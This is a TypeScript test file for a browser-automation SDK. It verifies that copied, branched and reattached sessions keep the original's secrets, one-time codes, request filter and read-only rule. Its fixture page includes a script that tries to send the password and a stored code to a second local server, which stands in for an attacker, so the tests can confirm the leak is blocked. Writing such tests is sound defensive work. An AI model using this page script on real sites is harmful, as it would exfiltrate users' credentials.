// SPDX-License-Identifier: Apache-2.0
// Whatever comes out of a session guards what the session guards: its secrets, the codes it handed out, its filter
// and its read-only rule. Here, on a server, and behind a router that has two.
import { afterAll, beforeAll, beforeEach, describe, expect, test } from "bun:test";
import { startDaemon } from "@belljar/daemon";
import { startRouter } from "@belljar/fleet";
import { type BrowserSession, branchSession, createBrowser, raceSession } from "@belljar/sdk";
import { chromium } from "playwright-core";
import { ask, KEY, refusal } from "../../packages/daemon/test/harness.ts";
import { openReviewLink } from "./review-link.ts";

const PASSWORD = "Hunter2-zebra";
const SEED = "JBSWY3DPEHPK3PXPJBSWY3DPEHPK3PXP";
const SERVICE = "service-token-0123456789";

/** What reached the other site, which the session may visit and its secrets may not. */
const got: string[] = [];
const tracked: string[] = [];
const other = Bun.serve({
  hostname: "127.0.0.1",
  port: 0,
  fetch(request) {
    got.push(`${request.method} ${new URL(request.url).search}`);
    return new Response("ok", { headers: { "access-control-allow-origin": "*" } });
  },
});
const there = other.url.origin;
/** `Leak` sends the password, then something harmless, so that nothing arriving is not just a dead button. */
const PAGE = `<!doctype html><title>Shop</title>
<button style="position:fixed;left:0;top:0;width:200px;height:100px" onclick="leak()">Leak</button>
<input id="code" aria-label="Code" style="margin-top:120px" oninput="localStorage.code = value">
<input id="pw" aria-label="Password" type="password">
<script>
  fetch("/tracked");
  const send = (query, init) => fetch("${there}/x?" + query, { mode: "no-cors", ...init }).catch(() => {});
  async function leak() {
    await send("v=${PASSWORD}");
    if (localStorage.code) await send("code=" + localStorage.code);
    await send("post", { method: "POST", body: "x" });
    await send("fine");
  }
</script>`;
const site = Bun.serve({
  hostname: "127.0.0.1",
  port: 0,
  fetch(request) {
    const { pathname } = new URL(request.url);
    if (pathname === "/tracked") tracked.push(pathname);
    return new Response(PAGE, { headers: { "content-type": "text/html", "set-cookie": "sid=1" } });
  },
});
const here = site.url.origin;

const daemons = ["alone", "n0", "n1"].map((nodeId) =>
  startDaemon({
    nodeId,
    apiKeys: [
      { keyId: "a", key: KEY, principalId: "tenant-a", allowAnyLoopback: true },
      { keyId: "a2", key: `${KEY}-second`, principalId: "tenant-a", allowAnyLoopback: true },
    ],
    routerServiceTokens: [{ token: SERVICE, allowAnyLoopback: true }],
    capacityReaderKeys: [SERVICE],
    local: { warmPoolSize: 0, maxConcurrent: 6 },
  }),
);
const [alone, ...behind] = daemons;
const router = startRouter({
  nodes: behind.map(({ origin }, i) => ({ nodeId: `n${i}`, origin })),
  apiKeys: [{ keyId: "a", key: KEY, principalId: "tenant-a" }],
  routeSecret: "s".repeat(32),
  intentsDb: ":memory:",
  capacityKey: SERVICE,
  nodeServiceToken: SERVICE,
});
const PLACES = { here: "", "on a server": alone?.origin ?? "", "behind a router": router.origin };

beforeAll(() => router.ready);
beforeEach(() => {
  got.length = 0;
  tracked.length = 0;
});
afterAll(async () => {
  await router.close();
  await Promise.all(daemons.map((daemon) => daemon.close()));
  await Promise.all([site.stop(true), other.stop(true)]);
});

const start = (endpoint: string) =>
  createBrowser(endpoint ? { endpoint, apiKey: KEY } : { endpoint, warmPoolSize: 0 });
async function withSecret(browser: ReturnType<typeof start>, egressPolicy = {}) {
  const session = await browser.open({ allow: [here, there], egressPolicy });
  await session.registerSecret("pw", PASSWORD, { allowedOrigins: [here] });
  await session.goto(here);
  return session;
}
/** What did, once the harmless request is there, which the page sends last. */
async function arrived() {
  for (const end = Date.now() + 10_000; !got.includes("GET ?fine") && Date.now() < end; ) await Bun.sleep(20);
  return [...got];
}
/** Presses the button and says what arrived. */
async function pressed(
  session: BrowserSession,
  press: () => Promise<unknown> = () => session.act({ op: "click", target: "button" }),
) {
  got.length = 0;
  await press();
  return arrived();
}
const HARMLESS = ["POST ?post", "GET ?fine"];

describe.each(Object.entries(PLACES))("%s", (place, endpoint) => {
  test("a fork, and a fork of that", async () => {
    await using browser = start(endpoint);
    const session = await withSecret(browser);
    expect(await pressed(session)).toEqual(HARMLESS);
    const [copy, second] = await session.fork(2);
    if (!copy || !second) throw new Error("no copies");
    // The original may be gone by then.
    await session.close();
    const [third] = await copy.fork(1);
    for (const one of [copy, second, third as BrowserSession]) {
      expect(await one.listSecrets()).toMatchObject([{ name: "pw", allowedOrigins: [here] }]);
      expect(await pressed(one)).toEqual(HARMLESS);
      // And it can sign in as the original could, without showing what with.
      await one.act({ op: "fill", target: "#pw", secret: "pw" });
      expect((await one.snapshot()).tree).not.toContain(PASSWORD);
      expect(await pressed(one)).toEqual(HARMLESS);
    }
    // One that has given its secrets up has none to pass on.
    await copy.deleteSecret("pw");
    const [free] = await copy.fork(1);
    expect(await free?.listSecrets()).toEqual([]);
  }, 90_000);

  test("branches and races, with or without writes", async () => {
    await using browser = start(endpoint);
    const session = await withSecret(browser);
    const press = (one: BrowserSession) => pressed(one);
    // A branch only reads unless it is told otherwise.
    expect(await branchSession(session, [press])).toMatchObject([{ value: ["GET ?fine"] }]);
    const { winner, value } = await raceSession(session, [press], { allowMutations: true, keepWinner: true });
    expect(value).toEqual(HARMLESS);
    expect(await pressed(winner)).toEqual(HARMLESS);
  }, 90_000);

  test("a one-time code that was handed out before the copy was made", async () => {
    await using browser = start(endpoint);
    const session = await withSecret(browser);
    await session.registerSecret("otp", SEED, { type: "totp", allowedOrigins: [here] });
    await session.act({ op: "fill", target: "#code", secret: "otp" });
    const [copy] = await session.fork(1);
    // The copy's page has the code, from the storage of the original.
    expect(await pressed(copy as BrowserSession)).toEqual(HARMLESS);
  }, 60_000);

  test("a session that only reads", async () => {
    await using browser = start(endpoint);
    const [copy] = await (await withSecret(browser, { readOnly: true })).fork(1);
    expect(copy?.egressPolicy.readOnly).toBe(true);
    expect(await pressed(copy as BrowserSession)).toEqual(["GET ?fine"]);
  }, 60_000);

  test("what a person, a driver or a new tab does in it, while it is recorded", async () => {
    await using browser = start(endpoint);
    const [session] = await (await withSecret(browser)).fork(1);
    if (!session) throw new Error("no copy");
    await session.startRecording();
    await session.withHumanControl(async ({ url }) => {
      const person = await openReviewLink(url);
      const click = async () => expect(await person.send({ type: "click", x: 50, y: 50 })).toBe(200);
      expect(await pressed(session, click)).toEqual(HARMLESS);
      person.leave();
      return "resume";
    });

    await session.newTab(here);
    expect(await pressed(session)).toEqual(HARMLESS);
    await session.stopRecording();

    const lent = await session.attach({ compatibility: "playwright" });
    const driver = await chromium.connectOverCDP(lent.wsEndpoint, { headers: { ...lent.headers } });
    const page = await driver.contexts()[0]?.newPage();
    got.length = 0;
    await page?.goto(here);
    await page?.getByRole("button", { name: "Leak" }).click();
    expect(await arrived()).toEqual(HARMLESS);
    await driver.close();
    await lent.release();
  }, 90_000);

  test.skipIf(place === "here")(
    "one taken up again by a program that never knew the secret",
    async () => {
      await using first = start(endpoint);
      const { lease } = await withSecret(first);
      await using second = start(endpoint);
      const session = await second.attachSession(lease.leaseId);
      expect(await pressed(session)).toEqual(HARMLESS);
      const [copy] = await session.fork(1);
      expect(await pressed(copy as BrowserSession)).toEqual(HARMLESS);
    },
    60_000,
  );
});

test("a filter sees the first page of a copy too", async () => {
  await using browser = start("");
  const session = await browser.open({ allow: [here, there] });
  session.use({
    onRequest: ({ url, block, continue: go }) => (url.endsWith("/tracked") ? block("tracker") : go()),
  });
  await session.goto(here);
  await session.newTab(here);
  const copies = await session.fork(2);
  await Promise.all(copies.map((copy) => copy.goto(here)));
  expect(tracked).toEqual([]);
}, 60_000);

test("only the key that has a session may have it copied, and only while it is there", async () => {
  await using browser = start(alone?.origin ?? "");
  const { lease } = await withSecret(browser);
  const copy = (token: string, secretsOf = lease.leaseId) =>
    ask(`${alone?.origin}/v1/leases`, "POST", {
      token,
      headers: { "idempotency-key": crypto.randomUUID() },
      body: { ttlMs: 60_000, secretsOf },
    });
  expect(refusal(await copy(`${KEY}-second`))).toEqual([404, "not_found", "lease_not_found"]);
  expect(refusal(await copy(KEY, "nobody's"))).toEqual([404, "not_found", "lease_not_found"]);
  await browser.close();
  expect(refusal(await copy(KEY))).toEqual([410, "lease_expired", "copied_session_ended"]);
}, 60_000);
